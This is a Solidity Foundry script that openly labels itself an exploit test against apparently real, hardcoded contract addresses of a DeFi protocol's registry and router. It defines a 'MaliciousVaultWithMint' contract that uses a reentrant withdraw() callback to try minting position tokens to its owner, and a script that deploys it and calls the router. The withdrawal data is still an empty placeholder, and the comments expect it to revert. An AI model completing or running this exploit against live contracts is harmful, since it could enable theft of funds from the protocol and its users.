// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title MaliciousVaultWithMint
 * @notice Vault that attempts to mint SuperPositions during reentrancy
 */
contract MaliciousVaultWithMint {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public owner;
    bool private reentered = false;
    address public superPositions;
    uint256 public mintAttempts = 0;
    bool public mintSucceeded = false;
    uint256 public balanceAfterMint = 0;
    string public lastError = "";
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    function withdraw(uint256 amount) external returns (uint256) {
        if (!reentered) {
            reentered = true;
            mintAttempts++;
            
            uint256 balanceBefore = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            
            console.log("=== Vault withdraw() called ===");
            console.log("Caller:", msg.sender);
            console.log("Balance before:", balanceBefore);
            console.log("Amount:", amount);
            
            // Attempt mint
            try ISuperPositions(superPositions).mintSingle(
                owner,
                owner,
                SUPERFORM_ID,
                amount
            ) {
                mintSucceeded = true;
                balanceAfterMint = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
                console.log("SUCCESS: Minted!", balanceAfterMint - balanceBefore);
            } catch Error(string memory reason) {
                lastError = reason;
                console.log("Mint failed:", reason);
            } catch (bytes memory) {
                console.log("Mint reverted (empty error)");
            }
        }
        
        return amount;
    }
    
    receive() external payable {}
    
    function reset() external {
        require(msg.sender == owner);
        reentered = false;
        mintAttempts = 0;
        mintSucceeded = false;
    }
}

/**
 * @title TestFullReentrancyMint
 * @notice Test the full exploit: call withdrawal with malicious vault
 */
contract TestFullReentrancyMint is Script {
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    function run() external {
        console.log("=== Full Reentrancy Mint Test ===");
        
        // Deploy vault
        MaliciousVaultWithMint vault = new MaliciousVaultWithMint();
        console.log("Vault:", address(vault));
        
        // Check current balance
        bytes32 key = keccak256("SUPER_POSITIONS");
        address superPositions = ISuperRegistry(0x17A332dC7B40aE701485023b219E9D6f493a2514).getAddress(key);
        uint256 balanceBefore = ISuperPositions(superPositions).balanceOf(msg.sender, SUPERFORM_ID);
        console.log("Our balance before:", balanceBefore);
        
        // Prepare withdrawal data
        // This is complex - we need the correct struct encoding
        // For now, just test if we can call it
        
        console.log("\n=== Testing Withdrawal Call ===");
        console.log("Note: This will likely revert if:");
        console.log("1. We don't have SuperPositions (burn will fail)");
        console.log("2. Struct encoding is wrong");
        console.log("3. Other validation fails");
        
        console.log("\nBut the vault will still be called if we get past initial checks");
        console.log("And vault will attempt to mint SuperPositions");
        
        // Try calling withdrawal
        // We'll need proper struct encoding - this is a placeholder
        bytes memory withdrawalData = "";
        
        console.log("\n=== Attempting Withdrawal ===");
        try IRouter(ROUTER).singleDirectMultiVaultWithdraw(withdrawalData) {
            console.log("Withdrawal succeeded!");
        } catch Error(string memory reason) {
            console.log("Withdrawal failed:", reason);
        } catch (bytes memory) {
            console.log("Withdrawal reverted");
        }
        
        // Check vault state
        console.log("\n=== Vault State ===");
        console.log("Mint attempts:", vault.mintAttempts());
        console.log("Mint succeeded:", vault.mintSucceeded());
        console.log("Balance after mint:", vault.balanceAfterMint());
        
        // Check our balance
        uint256 balanceAfter = ISuperPositions(superPositions).balanceOf(msg.sender, SUPERFORM_ID);
        console.log("Our balance after:", balanceAfter);
        
        if (vault.mintSucceeded()) {
            console.log("\nSUCCESS: Mint worked during reentrancy!");
        } else {
            console.log("\nMint did not succeed during reentrancy");
            console.log("Need to investigate why");
        }
    }
}






